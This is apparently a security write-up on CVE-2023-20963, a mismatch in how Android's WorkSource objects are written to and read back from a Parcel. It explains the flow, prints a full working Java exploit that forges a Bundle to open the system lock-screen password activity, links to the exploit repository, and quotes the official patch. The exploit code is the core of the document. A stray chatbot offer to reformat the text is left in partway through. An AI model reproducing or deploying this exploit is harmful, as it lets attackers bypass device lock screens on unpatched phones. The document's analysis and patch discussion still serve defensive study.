
### **CVE-2023-20963**

**Attack Flow Overview:**

The attacker begins by manually crafting a Parcel subclass called WorkSource, creating an seems empty data payload (but actual put some important data after the seems empty payload) to bypass standard validation and security checks(during the unparcel(unserialize)), the system thinks it is empty so skipped the security checks). They then escalate privileges to root by manually setting the user and group to system, effectively granting the Parcel root-level access.

Next, the attacker writes a system Intent into the crafted parcel to trigger the launch of any high-priority system component. In the demo scenario, this was used to launch the system’s lock screen password activity—allowing the attacker to override the lock screen password directly.



---
**Full Exploit Chain (Simplified):**

```
[App constructs a Bundle]

    ↓

[Sends it to the system via Intent or IPC]

    ↓

[System service (e.g., ActivityManagerService) receives it]

    ↓

[System deserializes the Bundle] 

    ↓

[Target component executes logic using the Bundle content]
```
---
**Detailed Bundle Deserialization Flow:**

```
Parcel memory data (binary blob)

    ↓

Bundle.readFromParcel()

    ↓

BaseBundle.unparcel()

    ↓

Parses internal Map<String, Object>

    ↓

Returns a fully reconstructed Bundle object
```

  

---

Let me know if you’d like this formatted for a report, slide, or blog post!

The following program is originally intended by the Android system to allow apps to add their own account types in the system settings, such as adding a Google account:
```java
public class MyAuthenticator extends AbstractAccountAuthenticator {
    @Override
    public Bundle addAccount(...) {
        // This is originally meant to start the app’s own activity to handle user login or registration,
        // but here we construct a malicious system intent to launch a high-privilege application instead.
    }
}

```

## the exploit

the full exploit code check here:
[https://github.com/pwnipc/BadParcel/blob/main/app/src/main/java/com/example/badparcel/MyAuthenticator.java](https://github.com/pwnipc/BadParcel/blob/main/app/src/main/java/com/example/badparcel/MyAuthenticator.java)

```java
public class MyAuthenticator extends AbstractAccountAuthenticator {
	@Override
    public Bundle addAccount(AccountAuthenticatorResponse accountAuthenticatorResponse, String s, String s1, String[] strings, Bundle options) throws NetworkErrorException {
        final String TAG = "FadeMode";
Intent intent = new Intent();
        intent.setComponent(new ComponentName("com.android.settings", "com.android.settings.password.ChooseLockPassword"));
        Bundle bundle = new Bundle();
        Parcel obtain = Parcel.obtain();
        Parcel obtain2 = Parcel.obtain();
        Parcel obtain3 = Parcel.obtain();
        obtain2.writeInt(3);
        obtain2.writeInt(13);
        obtain2.writeInt(2);
        obtain2.writeInt(0);
        obtain2.writeInt(0);
        obtain2.writeInt(0);
        obtain2.writeInt(6);
        obtain2.writeInt(0);
        obtain2.writeInt(0);
        obtain2.writeInt(4);
        obtain2.writeString("android.os.WorkSource");
        obtain2.writeInt(-1);
        obtain2.writeInt(-1);
        obtain2.writeInt(-1);
        obtain2.writeInt(1);
        obtain2.writeInt(-1);
        obtain2.writeInt(13);
        obtain2.writeInt(13);
        obtain2.writeInt(68);
        obtain2.writeInt(11);
        obtain2.writeInt(0);
        obtain2.writeInt(7);
        obtain2.writeInt(0);
        obtain2.writeInt(0);
        obtain2.writeInt(1);
        obtain2.writeInt(1);
        obtain2.writeInt(13);
        obtain2.writeInt(22);
        obtain2.writeInt(0);
        obtain2.writeInt(0);
        obtain2.writeInt(0);
        obtain2.writeInt(0);
        obtain2.writeInt(0);
        obtain2.writeInt(0);
        obtain2.writeInt(13);
        obtain2.writeInt(-1);
        int dataPosition = obtain2.dataPosition();
        obtain2.writeString("intent");
        obtain2.writeInt(4);
        obtain2.writeString("android.content.Intent");
        intent.writeToParcel(obtain3, 0);
        obtain2.appendFrom(obtain3, 0, obtain3.dataSize());
        int dataPosition2 = obtain2.dataPosition();
        obtain2.setDataPosition(dataPosition - 4);
        obtain2.writeInt(dataPosition2 - dataPosition);
        obtain2.setDataPosition(dataPosition2);
        int dataSize = obtain2.dataSize();
        Log.d(TAG, "length is " + Integer.toHexString(dataSize));
        obtain.writeInt(dataSize);
        obtain.writeInt(0x4c444E42);
        obtain.appendFrom(obtain2, 0, dataSize);
        obtain.setDataPosition(0);
        bundle.readFromParcel(obtain);
        Log.d(TAG, bundle.toString());
        return bundle;
    }
```
## the official patch comment

Reconcile WorkSource parcel and unparcel code.

Prior to this CL, WorkSources would Parcel their list of WorkChains as
-1 if null, or the size of the list followed by the list itself if
non-null. When reading it back in, on the other hand, they would check
if the size was positive, and only then read the list from the Parcel.
This works for all cases except when the WorkSource has an empty but
non-null list of WorkChains as the list would get written to the parcel,
but then never read on the other side.

If parceling a list was a no-op when empty this wouldn't be an issue,
but it must write at least its size into the parcel to know how many
elements to extract. In the empty list case, this single element is left
unread as the size is not positive which essentially corrupts any future
items read from that same parcelable.

# the patch
https://android.googlesource.com/platform/frameworks/base/+/266b3bddcf14d448c0972db64b42950f76c759e3
Bug: 220302519
Test: atest android.security.cts.WorkSourceTest#testWorkChainParceling
Change-Id: [I2fec40dfced420ca38e717059b0e95ee8ef9946a](https://android-review.googlesource.com/#/q/I2fec40dfced420ca38e717059b0e95ee8ef9946a)
```
iff --git [a/core/java/android/os/WorkSource.java](https://android.googlesource.com/platform/frameworks/base/+/2663e8aa43c64368420cc04b03f813b7f0cfb7d2/core/java/android/os/WorkSource.java) [b/core/java/android/os/WorkSource.java](https://android.googlesource.com/platform/frameworks/base/+/266b3bddcf14d448c0972db64b42950f76c759e3/core/java/android/os/WorkSource.java)
index 0b4a561..4e7a280 100644
--- a/core/java/android/os/WorkSource.java
+++ b/core/java/android/os/WorkSource.java

@@ -114,7 +114,7 @@
         mNames = in.createStringArray();
 
         int numChains = in.readInt();
-        if (numChains > 0) {
+        if (numChains >= 0) {
             mChains = new ArrayList<>(numChains);
             in.readParcelableList(mChains, WorkChain.class.getClassLoader());
         } else {
```

## the whole picture
![image](https://github.com/user-attachments/assets/4964e888-61a5-45f9-ab21-8d19b6706060)

